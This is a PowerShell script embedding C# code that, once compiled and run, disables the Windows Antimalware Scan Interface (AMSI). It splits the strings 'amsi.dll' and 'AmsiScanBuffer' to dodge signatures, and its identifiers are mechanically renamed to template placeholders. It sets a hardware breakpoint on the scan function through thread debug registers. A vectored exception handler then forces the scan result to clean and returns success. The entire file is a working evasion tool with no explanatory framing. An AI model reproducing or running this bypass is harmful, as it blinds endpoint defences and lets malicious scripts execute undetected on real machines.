$template_var_name_116 = @"
using System;
using System.Collections.Generic;
using System.Linq.Expressions;
using System.Linq;
using System.Runtime.CompilerServices;
using System.Net;
using System.Reflection;
using System.Runtime.InteropServices;

namespace Test
{
  
    public class Program
    {
        static string template_var_name_0 = "msi";
        static string template_var_name_1 = "anB";
        static string template_var_name_2 = "ff";
        static IntPtr template_var_name_3 = template_var_name_11.LoadLibrary("a" + template_var_name_0 + ".dll");
        static IntPtr template_var_name_4 = template_var_name_11.GetProcAddress(template_var_name_3, "A" + template_var_name_0 + "Sc" + template_var_name_1 + "u" + template_var_name_2 + "er");
        static IntPtr template_var_name_5 = Marshal.AllocHGlobal(Marshal.SizeOf(typeof(template_var_name_11.template_var_name_104)));
        
        public static void template_var_name_115()
        {

            template_var_name_11.template_var_name_104 template_var_name_6 = new template_var_name_11.template_var_name_104();
            template_var_name_6.template_var_name_65 = template_var_name_11.template_var_name_31.template_var_name_39;

            MethodInfo template_var_name_7 = typeof(Program).GetMethod("Handler", BindingFlags.Static | BindingFlags.Public);
            IntPtr template_var_name_8 = template_var_name_11.AddVectoredExceptionHandler(1, template_var_name_7.MethodHandle.GetFunctionPointer());
            
            // Saving our context to a struct
            Marshal.StructureToPtr(template_var_name_6, template_var_name_5, true);
            bool template_var_name_9 = template_var_name_11.GetThreadContext((IntPtr)(-2), template_var_name_5);
            template_var_name_6 = (template_var_name_11.template_var_name_104)Marshal.PtrToStructure(template_var_name_5, typeof(template_var_name_11.template_var_name_104));

            template_var_name_10(template_var_name_6, template_var_name_4, 0);

            template_var_name_11.SetThreadContext((IntPtr)(-2), template_var_name_5);

        }
        
        public static long Handler(IntPtr exceptions)
        {
            template_var_name_11.template_var_name_111 template_var_name_14 = new template_var_name_11.template_var_name_111();
            template_var_name_14 = (template_var_name_11.template_var_name_111)Marshal.PtrToStructure(exceptions, typeof(template_var_name_11.template_var_name_111));

            template_var_name_11.template_var_name_105 template_var_name_12 = new template_var_name_11.template_var_name_105();
            template_var_name_12 = (template_var_name_11.template_var_name_105)Marshal.PtrToStructure(template_var_name_14.template_var_name_112, typeof(template_var_name_11.template_var_name_105));

            template_var_name_11.template_var_name_104 template_var_name_15 = new template_var_name_11.template_var_name_104();
            template_var_name_15 = (template_var_name_11.template_var_name_104)Marshal.PtrToStructure(template_var_name_14.template_var_name_113, typeof(template_var_name_11.template_var_name_104));

            if (template_var_name_12.template_var_name_106 == template_var_name_11.template_var_name_29 && template_var_name_12.template_var_name_108 == template_var_name_4)
            {
                ulong template_var_name_13 = (ulong)Marshal.ReadInt64((IntPtr)template_var_name_15.template_var_name_83);

                // THE OUTPUT AMSIRESULT IS A POINTER, NOT THE EXPLICIT VALUE AAAAAAAAAA
                IntPtr template_var_name_16 = Marshal.ReadIntPtr((IntPtr)(template_var_name_15.template_var_name_83 + (6 * 8))); // 5th arg, swap it to clean
                //Console.WriteLine("Buffer: 0x{0:X}", (long)template_var_name_15.template_var_name_87);
                //Console.WriteLine("Scan Result: 0x{0:X}", Marshal.ReadInt32(template_var_name_16));

                Marshal.WriteInt32(template_var_name_16, 0, template_var_name_11.template_var_name_30);

                template_var_name_15.template_var_name_95 = template_var_name_13;
                template_var_name_15.template_var_name_83 += 8;
                template_var_name_15.template_var_name_79 = 0; // S_OK
                
                Marshal.StructureToPtr(template_var_name_15, template_var_name_14.template_var_name_113, true); //Paste our altered template_var_name_6 back in TO THE RIGHT STRUCT
                return template_var_name_11.template_var_name_27;
            }
            else
            {
                return template_var_name_11.template_var_name_28;
            }

        }
        public static void template_var_name_10(template_var_name_11.template_var_name_104 template_var_name_6, IntPtr template_var_name_18, int template_var_name_17)
        {

            switch (template_var_name_17)
            {
                case 0:
                    template_var_name_6.template_var_name_73 = (ulong)template_var_name_18.ToInt64();
                    break;
                case 1:
                    template_var_name_6.template_var_name_74 = (ulong)template_var_name_18.ToInt64();
                    break;
                case 2:
                    template_var_name_6.template_var_name_75 = (ulong)template_var_name_18.ToInt64();
                    break;
                case 3:
                    template_var_name_6.template_var_name_76 = (ulong)template_var_name_18.ToInt64();
                    break;
            }

            //Set template_var_name_22 16-31 as 0, which sets
            //template_var_name_73-template_var_name_76 HBP's for execute HBP
            template_var_name_6.template_var_name_78 = template_var_name_19(template_var_name_6.template_var_name_78, 16, 16, 0);

            //Set DRx HBP as enabled for local mode
            template_var_name_6.template_var_name_78 = template_var_name_19(template_var_name_6.template_var_name_78, (template_var_name_17 * 2), 1, 1);
            template_var_name_6.template_var_name_77 = 0;

            // Now copy the changed template_var_name_6 into the original struct
            Marshal.StructureToPtr(template_var_name_6, template_var_name_5, true);
        }
        public static ulong template_var_name_19(ulong template_var_name_20, int template_var_name_21, int template_var_name_22, ulong template_var_name_24)
        {
            ulong mask = (1UL << template_var_name_22) - 1UL;
            template_var_name_20 = (template_var_name_20 & ~(mask << template_var_name_21)) | (template_var_name_24 << template_var_name_21);
            return template_var_name_20;
        }
    }
    public class template_var_name_11
    {
        public const Int32 template_var_name_27 = -1;
        public const Int32 template_var_name_28 = 0;
        public const UInt32 template_var_name_29 = 0x80000004;
        public const Int32 template_var_name_30 = 0;

        [DllImport("kernel32.dll", SetLastError = true)]
        public static extern bool SetThreadContext(IntPtr hThread, IntPtr lpContext);
        [DllImport("kernel32.dll", SetLastError = true)]
        public static extern bool GetThreadContext(IntPtr hThread, IntPtr lpContext);
        [DllImport("kernel32.dll", SetLastError = true)]
        public static extern IntPtr GetProcAddress(IntPtr hModule, string procName);
        [DllImport("kernel32", SetLastError = true, CharSet = CharSet.Ansi)]
        public static extern IntPtr LoadLibrary([MarshalAs(UnmanagedType.LPStr)] string lpFileName);

        [DllImport("Kernel32.dll")]
        public static extern IntPtr AddVectoredExceptionHandler(uint First, IntPtr Handler);
        [Flags]
        public enum template_var_name_31 : uint
        {
            template_var_name_32 = 0x100000,
            template_var_name_33 = template_var_name_32 | 0x01,
            template_var_name_34 = template_var_name_32 | 0x02,
            template_var_name_35 = template_var_name_32 | 0x04,
            template_var_name_36 = template_var_name_32 | 0x08,
            template_var_name_37 = template_var_name_32 | 0x10,
            template_var_name_39 = template_var_name_33 | template_var_name_34 | template_var_name_35 | template_var_name_36 | template_var_name_37
        }
        [StructLayout(LayoutKind.Sequential)]
        public struct template_var_name_40
        {
            public ulong template_var_name_41;
            public long template_var_name_42;

            public override string ToString()
            {
                return string.Format("template_var_name_41:{0}, template_var_name_42:{1}", this.template_var_name_41, this.template_var_name_42);
            }
        }


        [StructLayout(LayoutKind.Sequential, Pack = 16)]
        public struct template_var_name_43
        {
            public ushort template_var_name_44;
            public byte template_var_name_45;
            public byte template_var_name_46;
            public ushort template_var_name_47;
            public uint template_var_name_48;
            public ushort template_var_name_49;
            public ushort template_var_name_50;
            public uint template_var_name_51;
            public ushort template_var_name_52;
            public ushort template_var_name_53;
            public uint template_var_name_54;
            public uint template_var_name_55;

            [MarshalAs(UnmanagedType.ByValArray, SizeConst = 8)]
            public template_var_name_40[] template_var_name_56;

            [MarshalAs(UnmanagedType.ByValArray, SizeConst = 16)]
            public template_var_name_40[] template_var_name_57;

            [MarshalAs(UnmanagedType.ByValArray, SizeConst = 96)]
            public byte[] template_var_name_58;
        }

        [StructLayout(LayoutKind.Sequential, Pack = 16)]
        public struct template_var_name_104
        {
            public ulong template_var_name_59;
            public ulong template_var_name_60;
            public ulong template_var_name_61;
            public ulong template_var_name_62;
            public ulong template_var_name_63;
            public ulong template_var_name_64;

            public template_var_name_31 template_var_name_65;
            public uint template_var_name_54;

            public ushort template_var_name_66;
            public ushort template_var_name_67;
            public ushort template_var_name_68;
            public ushort template_var_name_69;
            public ushort template_var_name_70;
            public ushort template_var_name_71;
            public uint template_var_name_72;

            public ulong template_var_name_73;
            public ulong template_var_name_74;
            public ulong template_var_name_75;
            public ulong template_var_name_76;
            public ulong template_var_name_77;
            public ulong template_var_name_78;

            public ulong template_var_name_79;
            public ulong template_var_name_80;
            public ulong template_var_name_81;
            public ulong template_var_name_82;
            public ulong template_var_name_83;
            public ulong template_var_name_84;
            public ulong template_var_name_85;
            public ulong template_var_name_86;
            public ulong template_var_name_87;
            public ulong template_var_name_88;
            public ulong template_var_name_89;
            public ulong template_var_name_90;
            public ulong template_var_name_91;
            public ulong template_var_name_92;
            public ulong template_var_name_93;
            public ulong template_var_name_94;
            public ulong template_var_name_95;

            public template_var_name_43 template_var_name_96;

            [MarshalAs(UnmanagedType.ByValArray, SizeConst = 26)]
            public template_var_name_40[] template_var_name_97;
            public ulong template_var_name_98;

            public ulong template_var_name_99;
            public ulong template_var_name_100;
            public ulong template_var_name_101;
            public ulong template_var_name_102;
            public ulong template_var_name_103;
        }
        [StructLayout(LayoutKind.Sequential)]
        public struct template_var_name_105
        {
            public uint template_var_name_106;
            public uint template_var_name_107;
            public IntPtr template_var_name_12;
            public IntPtr template_var_name_108;
            public uint template_var_name_109;
            [MarshalAs(UnmanagedType.ByValArray, SizeConst = 15, ArraySubType = UnmanagedType.U4)] public uint[] template_var_name_110;
        }
        [StructLayout(LayoutKind.Sequential)]
        public struct template_var_name_111
        {
            public IntPtr template_var_name_112;
            public IntPtr template_var_name_113;
        }
    }
}

"@

Add-Type -TypeDefinition $template_var_name_116

[Test.Program]::template_var_name_115()
